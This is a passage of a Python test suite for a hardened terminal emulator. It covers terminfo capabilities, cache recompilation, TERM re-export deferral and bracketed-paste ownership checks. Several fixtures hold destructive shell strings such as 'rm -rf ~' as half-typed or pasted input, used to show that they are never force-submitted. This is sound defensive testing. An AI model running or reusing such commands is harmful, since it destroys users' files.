# The two entries are a PROMISE to the shell, made over the terminfo protocol, and
# the renderer is what keeps it. The cancel-list greps above are a hand-written
# list, so a capability INHERITED from xterm-16color and never thought about is
# invisible to them. Enumerate the compiled entries instead and hold every
# surviving capability to the renderer's real behaviour, in BOTH line_edits
# states. This is what catches the promise the two features break together.
import subprocess as _sp                                            # noqa: E402
from secure_terminal.sanitize import feed_line_edits as _fle        # noqa: E402
from secure_terminal.sanitize import cells_to_runs as _c2r          # noqa: E402
# ncurses itself does the parameter expansion (via tput), so the bytes checked
# are the bytes a real program emits. Deliberately NOT the curses module: an
# in-process setupterm/tparm segfaults this Qt suite.


def _entry_caps(entry):
    """name -> expanded escape string, for every STRING capability the compiled
    `entry` advertises."""
    env = dict(os.environ, TERMINFO=_tdir, TERM=entry)
    out = _sp.run(['infocmp', '-1', '-x', entry], env=env, check=True,
                  capture_output=True, text=True, timeout=15).stdout
    caps = {}
    for line in out.splitlines():
        line = line.strip().rstrip(',')
        if line.startswith('#') or '=' not in line:
            continue
        name, _, value = line.partition('=')
        nparams = 0
        for n in ('1', '2', '3', '4', '5', '6', '7', '8', '9'):
            if '%p' + n in value:
                nparams = max(nparams, int(n))
        args = [name] + ['1'] * nparams
        got = _sp.run(['tput', '-T', entry] + args, env=env, check=False,
                      capture_output=True, timeout=15)
        if got.returncode == 0 and got.stdout:
            caps[name] = got.stdout.decode('latin-1')
    return caps


def _renders_to(text, line_editing):
    """What the CLI cell model puts on screen for `text`."""
    comp, cells, _col, _sgr, wraps, _rp6 = _fle([], 0, {}, text, 0, line_editing)
    runs, _p = _c2r(comp, cells, 'detail', False, wraps=wraps)
    return ''.join(t for t, _k in runs)


_CAPS_EDIT = _entry_caps('secure-terminal')
_CAPS_NOEDIT = _entry_caps('secure-terminal-noedit')
ok(len(_CAPS_EDIT) > 20 and len(_CAPS_NOEDIT) > 20,
   'the compiled entries enumerate their capabilities')

# 1. No surviving capability may expand to an OSC or DCS introducer. Every OSC
# feature is neutralized by default and DCS is always stripped, so advertising
# one promises a side effect that is dropped on the floor (Cs/Cr were OSC 12/112
# cursor colour; xr was the DCS xterm version query).
for _entry, _caps in (('secure-terminal', _CAPS_EDIT),
                      ('secure-terminal-noedit', _CAPS_NOEDIT)):
    _osc = sorted(n for n, v in _caps.items() if '\x1b]' in v or '\x1bP' in v)
    eq(_osc, [], '%s advertises no OSC/DCS capability' % _entry)

# 2. Every advertised capability that emits an ESCAPE must be CONSUMED whole --
# it may move the cursor or set a colour, but it must leak no BODY glyph on
# screen. A capability the stripper does not match leaks its body as unmarked
# text, which is how the charset designators (smacs=ESC ( 0, and ESC ( B from
# every sgr0) used to print "(0" / "(B".
# The forward/absolute cursor moves (cuf/cuf1/hpa) are the one legitimate
# render: like a real VT they blank-pad the skipped columns, so from the
# append-only margin they leave trailing SPACES (never the escape body). Strip
# spaces before the leak check -- a leaked body always carries a non-space byte
# (a letter, digit or a marked box for a surviving ESC), so this still catches
# every real leak while allowing the honest pad.
# k* capabilities are the INPUT side (bytes the terminal sends when a key is
# pressed), never program output, so they are not the renderer's to consume.
for _entry, _caps, _le in (('secure-terminal', _CAPS_EDIT, 'full'),
                           ('secure-terminal-noedit', _CAPS_NOEDIT, 'read-safe')):
    _leaky = sorted(n for n, v in _caps.items()
                    if not n.startswith('k') and '\x1b' in v
                    and _renders_to(v, _le).strip(' ') != '')
    eq(_leaky, [], '%s: every escape-emitting capability leaks no body glyph' % _entry)

# 3. The two-way lock between the cursor/erase family and the renderer. An
# advertised op MUST be honoured (or the shell's redraw silently does nothing);
# a cancelled op MUST NOT be (or line_edits=false is append-only in name only).
# Both directions matter: this is the clash the -noedit entry exists to prevent.
# cap -> (its escape, a probe whose render CHANGES when the op is honoured).
# The forward moves (cuf/cuf1) and erase-to-EOL (el) must first move the cursor OFF
# the append-only margin, or with no line width they clamp to end-of-line and prove
# nothing. That pre-positioning uses BACKSPACE (cub1 = \b), which is honoured in BOTH
# settings -- NOT a CSI cub/hpa move, which noedit cancels: were the setup itself
# cancelled, the probe could never leave the margin and a real "noedit still honours
# cuf/el" regression would pass undetected. cub/hpa/el1 are self-contained (the tested
# op is also the only move), so they need no separate setup.
_CURSOR_FAMILY = {
    'cuf': ('\x1b[2C', 'abcdef\b\b\b\b\x1b[2CX'),
    'cuf1': ('\x1b[C', 'abcdef\b\b\b\b\x1b[CX'),
    'cub': ('\x1b[2D', 'abc\x1b[2DX'),
    'hpa': ('\x1b[2G', 'abc\x1b[2GX'),
    'el': ('\x1b[K', 'abcdef\b\b\b\x1b[K'),
    'el1': ('\x1b[1K', 'abc\x1b[1K'),
}
for _entry, _caps, _le in (('secure-terminal', _CAPS_EDIT, 'full'),
                           ('secure-terminal-noedit', _CAPS_NOEDIT, 'read-safe')):
    for _cap, (_esc, _sample) in _CURSOR_FAMILY.items():
        _acted = _renders_to(_sample, _le) != _renders_to(
            _sample.replace(_esc, ''), _le)
        eq(_acted, _cap in _caps,
           '%s: %s is honoured by the renderer exactly when advertised'
           % (_entry, _cap))

# cub1 is \b -- a raw control byte, honoured in BOTH settings, so it must stay
# advertised in both. (Cancelling it would over-restrict; keeping it while the
# renderer ignored it would be the same clash in reverse.)
for _entry, _caps, _le in (('secure-terminal', _CAPS_EDIT, 'full'),
                           ('secure-terminal-noedit', _CAPS_NOEDIT, 'read-safe')):
    ok('cub1' in _caps, '%s advertises cub1 (backspace)' % _entry)
    eq(_renders_to('abc\bX', _le), 'abX',
       '%s honours backspace in full/read-safe' % _entry)

# 4. The -noedit entry may only ever be a SUBSET: it exists to cancel caps, so a
# capability it advertises that the full entry does not is drift, not intent.
eq(sorted(set(_CAPS_NOEDIT) - set(_CAPS_EDIT)), [],
   'the append-only entry advertises nothing the full entry does not')

# 5. CLASH between the shipped source and the COMPILED artifact: cli_terminfo_dir
# caches the compilation, so a cache that outlives a changed .ti keeps advertising
# the old capability set to every shell -- the renderer moves on, the promise does
# not. (Found the hard way: a cache predating the -noedit entry made this very
# audit read a capability set that no longer existed in the source.)
# Isolated cache: the probe writes a BOGUS compiled entry, which must never be
# left where a later test (or a real shell) could read it as terminfo.
import tempfile as _tf                                              # noqa: E402
import shutil as _shutil                                            # noqa: E402
_prev_cache = os.environ.get('XDG_CACHE_HOME')
_tmpcache = _tf.mkdtemp(prefix='st-terminfo-')
os.environ['XDG_CACHE_HOME'] = _tmpcache
_stale = os.path.join(_tmpcache, 'secure-terminal', 'terminfo')
os.makedirs(os.path.join(_stale, 's'), exist_ok=True)
_stale_file = os.path.join(_stale, 's', 'secure-terminal')
# BOTH entries are written, so the cache is complete and only its AGE can reject
# it -- otherwise this would re-test the both-entries rule and never reach the
# mtime comparison at all.
_stale_files = [_stale_file, os.path.join(_stale, 's', 'secure-terminal-noedit')]


def _write_stale(offset):
    for _p in _stale_files:
        with open(_p, 'wb') as _fh:
            _fh.write(b'stale')
        os.utime(_p, (os.path.getmtime(_ti) + offset,
                      os.path.getmtime(_ti) + offset))


_write_stale(-60)
_got_dir = _timod.cli_terminfo_dir()
ok(_got_dir is not None, 'a stale cache still yields a terminfo dir')
with open(os.path.join(_got_dir, 's', 'secure-terminal'), 'rb') as _sfh:
    _compiled = _sfh.read()
ok(_compiled != b'stale',
   'a compiled entry older than the .ti source is RECOMPILED, not served stale')
# the recompilation is a real, complete one: BOTH entries resolve from it
eq(_sp.run(['tput', '-T', 'secure-terminal-noedit', 'cub1'],
           env=dict(os.environ, TERMINFO=_got_dir), check=False,
           capture_output=True, timeout=15).returncode, 0,
   'the refreshed compilation carries the append-only entry too')
# D (tic write-side TOCTOU): the recompile stages into a private dir then os.replace's
# each entry into a REAL 's/' via O_NOFOLLOW dir FDs, so a planted symlink is replaced
# (never written through). The symlink-follow it closes is a race the old unlink-then-tic
# only mitigated; these guard the new staging path lands real files and leaves no residue.
ok(os.path.isdir(os.path.join(_got_dir, 's'))
   and not os.path.islink(os.path.join(_got_dir, 's')),
   'D: the compiled s-subdir is a real directory')
ok(all(os.path.isfile(_p) and not os.path.islink(_p) for _p in
       (os.path.join(_got_dir, 's', _n)
        for _n in ('secure-terminal', 'secure-terminal-noedit'))),
   'D: both compiled entries land as real regular files')
ok(not [_d for _d in os.listdir(_got_dir) if _d.startswith('.tic-')],
   'D: no tic staging residue is left in the cache dir')
# ...and a cache NEWER than the source is served as-is (no needless recompile)
_write_stale(+60)
## C5: Recompile check tests the file bytes are unchanged, not the path
with open(_stale_file, 'rb') as _bf:
    _before_bytes = _bf.read()
_timod.cli_terminfo_dir()
with open(_stale_file, 'rb') as _bf:
    _after_bytes = _bf.read()
eq(_before_bytes, _after_bytes,
   'a compiled entry newer than the source is served from cache')
if _prev_cache is None:
    del os.environ['XDG_CACHE_HOME']
else:
    os.environ['XDG_CACHE_HOME'] = _prev_cache
_shutil.rmtree(_tmpcache, ignore_errors=True)
# end-to-end: a CLI-mode child actually sees TERM=secure-terminal
## C3: Read until a full line/record (newline) is present to prevent split-read truncation flake
_te = SecureTerminal(command=['sh', '-c', 'printf T=$TERM\\n'])
_ebuf = b''
_estart = _time.monotonic()
import fcntl as _fcntl2                                             # noqa: E402
_fcntl2.fcntl(_te._fd, _fcntl2.F_SETFL,
              _fcntl2.fcntl(_te._fd, _fcntl2.F_GETFL) | os.O_NONBLOCK)
while _time.monotonic() - _estart < 1.5:
    import select as _sel2
    _r, _selw, _selx = _sel2.select([_te._fd], [], [], 0.05)
    if _te._fd in _r:
        try:
            _chunk = os.read(_te._fd, 4096)
        except OSError:
            break
        if not _chunk:
            break
        _ebuf += _chunk
        if b'T=' in _ebuf and b'\n' in _ebuf:
            break
_te.close()
ok(b'T=secure-terminal' in _ebuf, 'the child process actually gets TERM=secure-terminal')


def _child_term_env(term):
    """Read back what the child's TERM actually was. The ctor FORKS, so this is the
    only assertion that catches a line_edits value applied too late -- _child_term()
    is evaluated lazily and would report the post-fork value either way."""
    buf = b''
    _fcntl2.fcntl(term._fd, _fcntl2.F_SETFL,
                  _fcntl2.fcntl(term._fd, _fcntl2.F_GETFL) | os.O_NONBLOCK)
    import select as _sel3                                          # noqa: E402
    start = _time.monotonic()
    while _time.monotonic() - start < 1.5:
        _r, _, _ = _sel3.select([term._fd], [], [], 0.05)
        if term._fd not in _r:
            continue
        try:
            chunk = os.read(term._fd, 4096)
        except OSError:
            break
        if not chunk:
            break
        buf += chunk
        if b'T=' in buf and b'\n' in buf:
            break
    return buf


# The window's line_editing default must reach the CTOR, which is what forks: applied
# afterwards via apply_line_editing it leaves the already-forked shell advertising
# el/cuf/hpa, so a non-full level changed only the display and completion still garbled.
_saved_dle = win._default_line_editing
_probe_cmd = ['sh', '-c', 'printf T=$TERM\\n']
win._default_line_editing = 'read-safe'
win.new_tab(command=_probe_cmd)
ok(b'T=secure-terminal-noedit' in _child_term_env(win.current()),
   'new_tab forks the child with the -noedit terminfo entry')
win._default_line_editing = 'full'
win.new_tab(command=_probe_cmd)
_dfl_term = _child_term_env(win.current())
ok(b'T=secure-terminal' in _dfl_term and b'-noedit' not in _dfl_term,
   'full (the default) forks with the normal CLI entry')
win._default_line_editing = _saved_dle
# a --line-editing launch spec must reach the ctor for the same reason
win._open_launch_tab({'command': _probe_cmd, 'line_editing': 'append-only'})
ok(b'T=secure-terminal-noedit' in _child_term_env(win.current()),
   'an append-only launch spec forks the child with the -noedit entry')

# CLI<->TUI toggle re-exports TERM for the new mode into the RUNNING shell (no
# restart, state preserved), and is REFUSED with an advisory while a program owns
# the terminal -- its terminfo cannot be changed under it (#63). command=None: the
# re-export only fires for the DEFAULT login shell, so this needs a shell tab.
_tg = SecureTerminal(command=None)
_tgadv: list[str] = []
_tg.advise_signal.connect(_tgadv.append)
_tgsent = spy_writes(_tg)
_tg.has_foreground_program = lambda: True             # a program is running
ok(_tg.apply_tui(True) is False and _tg._tui is False,
   'apply_tui is refused while a program is running')
ok(any('shell prompt' in a for a in _tgadv),
   'the refusal advises switching at a shell prompt')
ok(_tgsent == [], 'a refused switch writes nothing to the shell')
_tg.has_foreground_program = lambda: False            # at a prompt now
ok(_tg.apply_tui(True) is True and _tg._tui is True,
   'apply_tui switches to TUI at a shell prompt')
# CR (\r), not \n: zsh's zle binds accept-line to CR, so \n would leave the
# re-export unsubmitted at the prompt (regression: TUI->CLI "not auto sent").
ok(b'export TERM=xterm-256color\r' in _tgsent,
   'CLI->TUI re-exports the full terminfo to the running shell, CR-terminated')
ok(not any(b'export TERM=xterm-256color\n' in s for s in _tgsent),
   'the re-export is NOT \\n-terminated (would not submit under zle)')
_tgsent.clear()
_tg.apply_tui(False)
ok(b'export TERM=secure-terminal\r' in _tgsent,
   'TUI->CLI re-exports the restricted terminfo to the running shell, CR-terminated')
_tg.close()

# A tab launched with `-- PROGRAM` runs that program as _pid, which
# has_foreground_program cannot tell from a bare shell, so the re-export is SKIPPED
# there -- else `export TERM=...` would be typed into the program (ai-review P1).
_tgc = SecureTerminal(command='/bin/cat')
_tgcsent = spy_writes(_tgc)
_tgc.has_foreground_program = lambda: False            # looks like "a prompt"
ok(_tgc.apply_tui(True) is True and _tgc._tui is True,
   'apply_tui still switches mode for a command tab')
ok(not any(b'export TERM=' in s for s in _tgcsent),
   'a command tab (command != None) never re-exports TERM into the program')
_tgc.close()

# --- a pending line DEFERS the re-export (pty injection) -----------------------
# `export TERM=...` is TYPED INPUT terminated by CR, so sending it while the user
# has a half-typed line makes the shell receive `<pending>export TERM=...` and RUN
# it -- an Enter nobody pressed, submitting their unfinished text. Verified against
# a real bash on a real pty: a pending `echo mark$((6*7))` came back as
# `mark42 export TERM=xterm-256color`. So: hold the re-export until the prompt is
# clear -- and never kill the line to make room, because discarding what someone
# typed is not ours to do.
_tgp = SecureTerminal(command=None)
_tgpadv: list[str] = []
_tgp.advise_signal.connect(_tgpadv.append)
_tgpsent = spy_writes(_tgp)
_tgp.has_foreground_program = lambda: False            # at a shell prompt
_tgp._line_buffer = 'rm -rf ~/important'               # half-typed, no Enter yet
ok(_tgp.apply_tui(True) is True and _tgp._tui is True,
   'the display still switches while a line is pending')
ok(_tgpsent == [],
   'a pending line defers the re-export: nothing is typed into the shell')
ok(not any(b'\r' in s for s in _tgpsent),
   'no accept-line reaches the shell, so the pending line is never force-submitted')
eq(_tgp._line_buffer, 'rm -rf ~/important',
   'the half-typed line is left intact (never killed to make room)')
ok(any('submitted or cleared' in a for a in _tgpadv),
   'the deferral is advised, not silent')
# It must still LAND once the prompt clears, or the live switch is merely broken.
# The terminal is in TUI mode now, where the line is not mirrored -- the accept-line
# keys still have to release the deferral, else it would wait forever.
key(_tgp, Qt.Key.Key_Return)                           # submits, clearing the prompt
ok(_tgp._line_buffer == '' and not _tgp._line_dirty,
   'accept-line in TUI mode releases the deferred re-export')
_tgpsent.clear()                                       # drop the CR itself
feed_output(_tgp, b'prompt$ ')                         # a returning prompt is the cue
ok(any(b'export TERM=xterm-256color\r' == s for s in _tgpsent),
   'the deferred re-export is sent once the line is clear')
ok(not getattr(_tgp, '_reexport_pending', False),
   'the deferral is cleared after it is sent')
_tgp.close()

# The same hazard with an INVISIBLE line: a history recall (Up) rewrites the real
# shell line without going through _line_buffer, so the buffer reads empty while
# the prompt is actually full. _line_dirty is what records "we cannot see this
# line" -- a line we cannot see is exactly the line a CR-terminated re-export must
# not be typed into.
_tgd = SecureTerminal(command=None)
_tgdsent = spy_writes(_tgd)
_tgd.has_foreground_program = lambda: False
key(_tgd, Qt.Key.Key_Up)                               # recall a previous command
ok(_tgd._line_dirty and _tgd._line_buffer == '',
   'history recall marks the line unmirrored')
_tgdsent.clear()                                       # drop the arrow sequence
_tgd.apply_tui(True)
ok(_tgdsent == [],
   'a recalled (unmirrored) line defers the re-export too')
_tgd.close()

# The same hazard reached from TUImode. TUI never mirrors the shell's line, so
# text typed at a BARE prompt (no foreground program) touches neither _line_buffer
# nor -- until now -- _line_dirty. Left unflagged, a TUI->CLI switch fired an
# immediate CR-terminated re-export that concatenated onto and SUBMITTED that
# typed line: an Enter nobody pressed. So a TUI keystroke at a bare prompt marks
# the line dirty, and the switch defers exactly like a mirrored CLI line.
_tt = SecureTerminal(command=None, tui=True)
_ttsent = spy_writes(_tt)
_tt.has_foreground_program = lambda: False              # bare shell prompt
key(_tt, Qt.Key.Key_L, 'l')                             # type `ls` at the TUI prompt
key(_tt, Qt.Key.Key_S, 's')
ok(_tt._line_dirty and _tt._line_buffer == '',
   'typing at a bare TUI prompt marks the line dirty (the buffer stays unmirrored)')
ok(_tt._line_pending(),
   '_line_pending() sees the TUI-typed line, so a re-export must wait for it')
_ttsent.clear()
_tt.apply_tui(False)                                    # flip TUI -> CLI
ok(_ttsent == [],
   'the TUI-typed line defers the re-export: nothing is typed into the shell')
ok(not any(b'\r' in s for s in _ttsent),
   'no CR is generated, so the typed line is never force-submitted')
# It must still LAND once the prompt clears, or the switch is merely broken. The
# tab is in CLI mode now; submitting the line releases the deferral.
key(_tt, Qt.Key.Key_Return)                             # user submits -> prompt clears
_ttsent.clear()                                         # drop the CR itself
feed_output(_tt, b'prompt$ ')                           # a returning prompt is the cue
ok(any(b'export TERM=secure-terminal\r' == s for s in _ttsent),
   'the deferred re-export lands once the TUI-typed line is submitted')
_tt.close()

# A history recall (Up) at a bare TUI prompt is the same hazard with an INVISIBLE
# line -- it marks dirty too (covers the mapped-key path, not just printable text).
_thh = SecureTerminal(command=None, tui=True)
spy_writes(_thh)                                        # sink the writes; not inspected
_thh.has_foreground_program = lambda: False
key(_thh, Qt.Key.Key_Up)                                # recall a previous command
ok(_thh._line_dirty,
   'history recall at a bare TUI prompt marks the line unmirrored')
_thh.close()

# But keys consumed by a FOREGROUND PROGRAM must NOT mark the line: a program that
# exits without an accept-line key (e.g. `less` quit with `q`) would otherwise
# strand the flag and defer the re-export forever.
_tp = SecureTerminal(command=None, tui=True)
_tpsent = spy_writes(_tp)
_tp.has_foreground_program = lambda: True               # a full-screen program owns it
_tp._line_dirty = False
key(_tp, Qt.Key.Key_Q, 'q')                             # e.g. `q` to quit less
ok(not _tp._line_dirty,
   'a keystroke into a running program does not mark the line (no stranded defer)')
# and because it was never stranded, once the program exits the switch re-exports
# immediately instead of deferring on a phantom pending line.
_tp.has_foreground_program = lambda: False              # program exited -> bare prompt
_tp.apply_tui(False)
ok(any(b'export TERM=secure-terminal\r' == s for s in _tpsent),
   'once the program exits, the switch re-exports immediately (nothing stranded)')
_tp.close()

# A bare shell prompt in TUI mode still submits real commands: switching to TUI,
# typing a command, and pressing Enter has to submit and settle the line. An empty
# prompt submits with nothing to reset; a program owning the terminal receives the
# accept-line directly.
_thk = SecureTerminal(command=None, tui=True)
_thksent = spy_writes(_thk)
_thk.has_foreground_program = lambda: False
_thk._line_dirty = False
_thk._line_buffer = ''
key(_thk, Qt.Key.Key_Return)
ok(b'\r' in _thksent,
   'an empty TUI prompt submits normally on accept-line')
# while a foreground program owns the terminal, accept-line goes to IT
_thksent.clear()
_thk.has_foreground_program = lambda: True
key(_thk, Qt.Key.Key_Return)
ok(b'\r' in _thksent,
   'a program owning the terminal receives accept-line directly')
_thk.close()

# A paste at a bare TUI shell prompt is a command the next Enter submits, so it must
# mark the line unverifiable too, keeping _line_pending() aware the prompt is held.
_tpp = SecureTerminal(command=None, tui=True)
spy_writes(_tpp)
_tpp.has_foreground_program = lambda: False
_tpp._line_dirty = False
_tpp._dispatch_paste('rm -rf ~', 'unicode')             # paste at a bare TUI prompt
ok(_tpp._line_dirty,
   'a paste at a bare TUI prompt marks the line unverifiable')
_tpp.has_foreground_program = lambda: True               # a program owns the terminal
_tpp._line_dirty = False
_tpp._dispatch_paste('data', 'unicode')                  # paste is the program's data
ok(not _tpp._line_dirty,
   'a paste delivered to a foreground TUI program does not mark the line')
_tpp.close()

# stale bracketed-paste bit (DEC 2004): a foreground program enables bracketed paste then
# dies WITHOUT disabling it (crash / kill -9 / dropped SSH); the sticky pyte bit must not
# keep _bracketed_paste_active() True for the RETURNING SHELL, or a multiline paste would
# be framed (200~/201~) and its embedded \r auto-run past the paste gate. Two defenses:
# the read path drops the stale bit on the foreground-program True->False edge, AND the
# gate requires a LIVE foreground program to OWN the bit (so a bit that latched without an
# observed edge is still not trusted).
_bpm = 2004 << 5
_bp = SecureTerminal(command=None, tui=True)
_bp.has_foreground_program = lambda: True                 # a program owns the terminal
_bp._foreground_pgrp = lambda: 7001                       # feed_output swaps _fd to a pipe (no tty)
_bp._read_exe = lambda pid: '/usr/bin/prog'               # the arming program's /proc identity
feed_output(_bp, b'\x1b[?2004h')                          # ...and turns bracketed paste on
ok(_bpm in _bp._screen.mode and _bp._bracketed_paste_active(),
   'bracketed paste is active while a live foreground program holds DEC 2004')
_bp.has_foreground_program = lambda: False                # the program dies (no ?2004l)
feed_output(_bp, b'user@host:~$ ')                        # the returning shell prompt
ok(_bpm not in _bp._screen.mode,
   'the stale DEC 2004 bit is dropped when the foreground program exits (edge clear)')
ok(not _bp._bracketed_paste_active(),
   'bracketed paste is NOT trusted for the returning shell (a multiline paste is reviewed)')
_bp.close()

# single-read TOCTOU: a program's ?2004h and its death can COALESCE into one os.read()
# (kill -9), so has_foreground_program is already False when the bit latches and the
# read-path edge never fires. The gate's live-foreground requirement still refuses to
# trust the latched-but-unowned bit -- closing the window the edge-clear alone cannot.
_bp2 = SecureTerminal(command=None, tui=True)
_bp2.has_foreground_program = lambda: False               # the program is already gone
feed_output(_bp2, b'\x1b[?2004h')                         # its ?2004h latches anyway
ok(_bpm in _bp2._screen.mode,
   'the 2004 bit latches even when the arming program is already gone (single read)')
ok(not _bp2._bracketed_paste_active(),
   'a latched 2004 bit with no live foreground program is NOT trusted (TOCTOU closed)')
_bp2.close()

# in-place exec of a foreground program: `exec B` keeps the pgid, so has_foreground_program
# stays True and no fg edge clears DEC 2004 -- but the pgid leader's /proc exe flips to B,
# which never armed bracketed paste. The gate must distrust the sticky bit (force-review B's
# multiline pastes), else the paste is 200~/201~-framed to a program that treats the embedded
# \r as live input. A successor that CLEARS then re-arms 2004 re-owns the bit and is trusted.
_bpx = SecureTerminal(command=None, tui=True)
_bpx.has_foreground_program = lambda: True                # a program owns the terminal throughout
_bpx._foreground_pgrp = lambda: 8123                      # stable fg pgid (feed_output has no tty)
_bpxexe = ['/usr/bin/vim']                                # program A
_bpx._read_exe = lambda pid: _bpxexe[0]
feed_output(_bpx, b'\x1b[?2004h')                         # A arms bracketed paste
ok(_bpx._bracket_owner == (8123, '/usr/bin/vim') and _bpx._bracketed_paste_active(),
   'bracketed paste is trusted while the arming foreground program (A) is live')
feed_output(_bpx, b'more output')                         # a later read while 2004 stays armed
ok(_bpx._bracket_owner == (8123, '/usr/bin/vim'),
   'a read while DEC 2004 stays armed keeps the original owner (no re-record)')
_bpxexe[0] = '/usr/bin/cat'                               # A execs -> B (same pgid, 2004 sticky)
ok(not _bpx._bracketed_paste_active(),
   'a fg in-place exec (exe flip, no 2004 clear) is NOT trusted -- the successor never armed it')
feed_output(_bpx, b'\x1b[?2004l')                         # B clears bracketed paste
ok(_bpx._bracket_owner is None, 'clearing DEC 2004 drops the recorded owner')
feed_output(_bpx, b'\x1b[?2004h')                         # B re-arms it as ITS own choice
ok(_bpx._bracketed_paste_active(),
   'a successor that clears then re-arms DEC 2004 re-owns it and is trusted again')
_bpx.close()

# DEC 2004 armed while the foreground pgid is unreadable (no tty / vanished mid-read): the
# owner cannot be recorded, so the gate cannot confirm ownership and force-reviews -- the safe
# default (never trust a bit whose owner is unknown).
_bpu = SecureTerminal(command=None, tui=True)
_bpu.has_foreground_program = lambda: True
_bpu._foreground_pgrp = lambda: None                      # fg pgid unreadable at arm time
feed_output(_bpu, b'\x1b[?2004h')
ok(_bpm in _bpu._screen.mode and _bpu._bracket_owner is None
   and not _bpu._bracketed_paste_active(),
   'DEC 2004 armed with an unreadable fg owner is NOT trusted (force-review)')
_bpu.close()

# E: a SHORT write of a bracketed paste (a wedged / slow child that reads only a prefix)
# leaves the child in bracketed-paste mode -- it swallows Ctrl+C and every later key into
# the still-open paste (a stuck terminal). The 201~ closer must be emitted best-effort on
# a short write, mirroring the OSC-52 short-write close-frame.
_bpsw = SecureTerminal(command=None, tui=True)
_bpsw.has_foreground_program = lambda: True               # a live fg program owns 2004
_bpsw._foreground_pgrp = lambda: 9100
_bpsw._read_exe = lambda pid: '/usr/bin/pager'
feed_output(_bpsw, b'\x1b[?2004h')
ok(_bpsw._bracketed_paste_active(),
   'E: bracketed paste is active for the framed short-write case')
_ew = []


def _short_write(data):
    _ew.append(data)
    # Deliver one byte short ONLY on the framed payload (the 200~-opened write), so the
    # 201~ closer is dropped -- exactly the wedged-child truncation the fix must recover.
    return len(data) - 1 if data.startswith(b'\x1b[200~') else len(data)


_bpsw._write = _short_write
_delivered = _bpsw._dispatch_paste('cmd1\ncmd2', 'unicode')   # multiline bracketed paste
ok(len(_ew) == 2 and _ew[0].startswith(b'\x1b[200~') and _ew[-1] == b'\x1b[201~',
   'E: a short bracketed-paste write best-effort emits the 201~ closer')
ok(_delivered is False,
   'E: a short bracketed-paste write is still reported as a partial delivery (False)')
_bpsw.close()

# TOCTOU: the fg pgrp can vanish (the program exits as a paste lands) between
# has_foreground_program()'s tcgetpgrp and _bracketed_paste_active()'s own read, so
# _foreground_pgrp() returns None. The REAL _read_exe(None) then raises TypeError
# ('/proc/%d/exe' % None) -- so _read_exe is NOT mocked here (a mock would hide the very
# bug). The gate must force-review (return False), never let that exception abort the paste.
_bpn = SecureTerminal(command=None, tui=True)
_bpn.has_foreground_program = lambda: True
_bpn._foreground_pgrp = lambda: 2 ** 30                   # a live-looking pgrp at arm time
feed_output(_bpn, b'\x1b[?2004h')                         # arm: owner recorded via the real _read_exe
_bpn._foreground_pgrp = lambda: None                      # fg pgrp vanishes before the gate reads
try:
    _bpn_active = _bpn._bracketed_paste_active()          # old code: _read_exe(None) -> TypeError
except TypeError:
    _bpn_active = 'TypeError'
ok(_bpn_active is False,
   'a vanished fg pgrp force-reviews (no uncaught TypeError from _read_exe(None))')
_bpn.close()

# A CLI-typed line carried into TUI stays in _line_buffer; editing it there with a
# key TUI cannot mirror (Backspace/Home/Delete) desyncs the buffer from the real
# shell line, so it must invalidate the buffer -- keeping _line_pending() honest so
# a CR-terminated re-export is not typed onto the edited line.
_tce = SecureTerminal(command=None, tui=True)
spy_writes(_tce)
_tce.has_foreground_program = lambda: False
_tce._line_buffer = '#rm -rf ~'                          # carried CLI line, commented
_tce._line_dirty = False
key(_tce, Qt.Key.Key_Backspace)                          # edit it in TUI (delete the #)
ok(_tce._line_dirty,
   'a TUI edit of a carried CLI line invalidates the stale buffer')
_tce.close()

# A no-op key at an EMPTY bare TUI prompt introduces no content, so it must NOT
# flag the line pending -- else the TUI->CLI switch would needlessly defer the
# re-export at a clean prompt, leaving TERM stale for the next command. Pure
# navigation (Left/Home/...) and deletion (Backspace/Delete) can only ACT on
# content a content-introducing key already flagged.
_tn = SecureTerminal(command=None, tui=True)
_tnsent = spy_writes(_tn)
_tn.has_foreground_program = lambda: False
key(_tn, Qt.Key.Key_Backspace)                          # no-op at an empty prompt
key(_tn, Qt.Key.Key_Left)                               # pure cursor move
ok(not _tn._line_dirty and not _tn._line_pending(),
   'navigation/deletion at an empty TUI prompt does not flag the line pending')
_tnsent.clear()
_tn.apply_tui(False)                                    # flip TUI -> CLI
ok(any(b'export TERM=secure-terminal\r' == s for s in _tnsent),
   'a clean prompt re-exports immediately -- no needless deferral for no-op keys')
_tn.close()

# The discard branch requires `not shift`, matching the control-byte branch below
# it: Ctrl+Shift+C is a copy shortcut, not a discard, so it must NOT clear the line.
# (The window filters Ctrl+Shift before _tui_key; this keeps the two branches self-
# consistent, so a clear can never fire without the matching byte being sent.)
_ts = SecureTerminal(command=None, tui=True)
spy_writes(_ts)
_ts.has_foreground_program = lambda: False
_ts._line_buffer = 'held'
_ts._tui_key(QKeyEvent(QEvent.Type.KeyPress, Qt.Key.Key_C,
                       Qt.KeyboardModifier.ControlModifier
                       | Qt.KeyboardModifier.ShiftModifier, ''))
ok(_ts._line_buffer == 'held',
   'Ctrl+Shift+C does not clear the line in _tui_key (it is not a discard)')
_ts.close()

# Toggling line editing live must re-export TERM too, not only re-render: the
# renderer stops honouring el/cuf/hpa, so a shell still told they work keeps
# emitting redraws that vanish (a mangled completion). Same reachability guard as
# the CLI/TUI switch.
_lex = SecureTerminal(command=None)
_lexadv: list[str] = []
_lex.advise_signal.connect(_lexadv.append)
_lexsent = spy_writes(_lex)
_lex.has_foreground_program = lambda: False           # at a shell prompt
_lex.apply_line_editing('read-safe')
ok(b'export TERM=secure-terminal-noedit\r' in _lexsent,
   'read-safe re-exports the -noedit terminfo entry, CR-terminated')
_lexsent.clear()
_lex.apply_line_editing('full')
ok(b'export TERM=secure-terminal\r' in _lexsent,
   'full re-exports the normal CLI terminfo entry')
_lexsent.clear()
# read-safe <-> append-only keep the SAME (-noedit) entry, so no re-export is typed --
# it is a display-only change. Get to read-safe first (that re-export is expected), clear,
# THEN switch to append-only and assert nothing more is written.
_lex.apply_line_editing('read-safe')
_lexsent.clear()
_lex.apply_line_editing('append-only')
ok(_lexsent == [], 'read-safe -> append-only re-exports nothing (same terminfo entry)')
eq(_lex.line_editing(), 'append-only', 'the append-only display change still applied')
_lexsent.clear()
_lex.has_foreground_program = lambda: True            # a program owns the terminal
_lex.apply_line_editing('full')
eq(_lex.line_editing(), 'full',
   'the display change still applies while a program is running')
ok(_lexsent == [], 'no export is typed into a running program')
ok(any('shell prompt' in a for a in _lexadv),
   'the unreachable re-export is advised, not silent')
_lex.close()

# TUI advertises xterm-256color either way, so a line-editing change there must not
# write a pointless export into the shell.
_lext = SecureTerminal(command=None, tui=True)
_lextsent = spy_writes(_lext)
